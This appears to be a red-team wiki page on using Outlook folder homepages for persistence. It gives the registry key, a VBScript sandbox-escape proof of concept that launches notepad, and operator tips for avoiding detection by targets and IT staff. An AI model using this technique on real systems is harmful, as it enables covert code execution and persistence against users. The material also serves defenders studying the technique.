# Outlook Homepages

- [Overview](#OutlookHomepages-Overview)
- [Example](#OutlookHomepages-Example)
- [Operation Security Considerations](#OutlookHomepages-OperationSecurityConsiderations)
- [Tools](#OutlookHomepages-Tools)
  - [Public](#OutlookHomepages-Public)
  - [Internal](#OutlookHomepages-Internal)
- [References](#OutlookHomepages-References)

# Overview

Outlook has a feature where "homepages" can be configured for folders such as "Inbox". The homepage can be pointed to either a local or remote HTML file that can optionally contain ActiveX and script components. It is possible to escape the script sandbox in this environment and use this this feature to gain code execution via Outlook.

Historically it was possible to set a user's homepage remotely (i.e. credentials -> remote code execution), but this has since been patched. This technique is typically only useful as a persistence technique since this patch.

[MITRE - ATT&CK - T1137.004: Office Application Startup: Outlook Home Page](https://attack.mitre.org/techniques/T1137/004/)

# Example

Find the appropriate registry key for the Outlook version and target folder, for example:

```
HKEY_CURRENT_USER\Software\Microsoft\Office\16.0\Outlook\WebView\Inbox
```

This registry key can be created if it doesn't exist.

Next set a URL value pointing to a URL you control.

Deliver script content from your URL (can be local or remote URL) such as the below example from [SensePost](https://sensepost.com/blog/2017/outlook-home-page-another-ruler-vector/):

```
<html>
<head>
<meta http-equiv="Content-Language" content="en-us">
<meta http-equiv="Content-Type" content="text/html; charset=windows-1252">
<title>Outlook</title>
<script id=clientEventHandlersVBS language=vbscript>
<!--
 Sub window_onload()
     Set Application = ViewCtl1.OutlookApplication
     Set cmd = Application.CreateObject("Wscript.Shell")
     cmd.Run("notepad")
 End Sub
-->

</script>
</head>

<body>
 <h1> Hello Alex </h1>
 <object classid="clsid:0006F063-0000-0000-C000-000000000046" id="ViewCtl1" data="" width="100%" height="100%"></object>
</body>
</html>
```

Note the use of a sandbox escape technique to get a Wscript.Shell object. Keep in mind this is a restricted scripting environment and is not equivalent to a full Windows Script Host environment.

When the target folder (Inbox) is opened in Outlook, the homepage URL will be fetched and script will be evaluated. This script will continue to be evaluated every time the folder is viewed. For remote URLs, the home page is typically cached the first time it is retrieved and Outlook won't refetch it until it is reopened. For local file:// URLs, the home page appears to be retrieved from disk each time the folder is viewed.

# Operation Security Considerations

- The homepage request will be sent with an unusual user agent: Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 10.0; WOW64; Trident/7.0; Microsoft Outlook 16.0.13628)
- A broken homepage URL will also break the target folder in Outlook. If you mess up your configuration or the server hosting the homepage in inaccessible this might cause targets to contact IT support.
- Your script content will be executed every time a user opens the target folder. Make sure you are happy for your payload to execute many times in a day because you won't get a chance to change the payload until Outlook is reopened (for remote URLs, does not apply to local file:// URLs). Consider using the Calendar folder (as used by Iranian APT groups) as this is likely to trigger less often than Inbox.

# Tools

## Public

- [Ruler](https://github.com/sensepost/ruler)

## Internal

- GUERRILLA RADIO can install Outlook homepage persistence and also host and deliver Outlook homepage payloads.

# References

- [SensePost - Outlook Home Page – Another Ruler Vector](https://sensepost.com/blog/2017/outlook-home-page-another-ruler-vector/)
- [FireEye - Breaking the Rules: A Tough Outlook for Home Page Attacks (CVE-2017-11774)](https://www.fireeye.com/blog/threat-research/2019/12/breaking-the-rules-tough-outlook-for-home-page-attacks.html)
- [FireEye - OVERRULED: Containing a Potentially Destructive Adversary](https://www.fireeye.com/blog/threat-research/2018/12/overruled-containing-a-potentially-destructive-adversary.html)
- [Microsoft - Outlook Home Page feature is missing in folder properties](https://support.microsoft.com/en-us/office/outlook-home-page-feature-is-missing-in-folder-properties-d207edb7-aa02-46c5-b608-5d9dbed9bd04)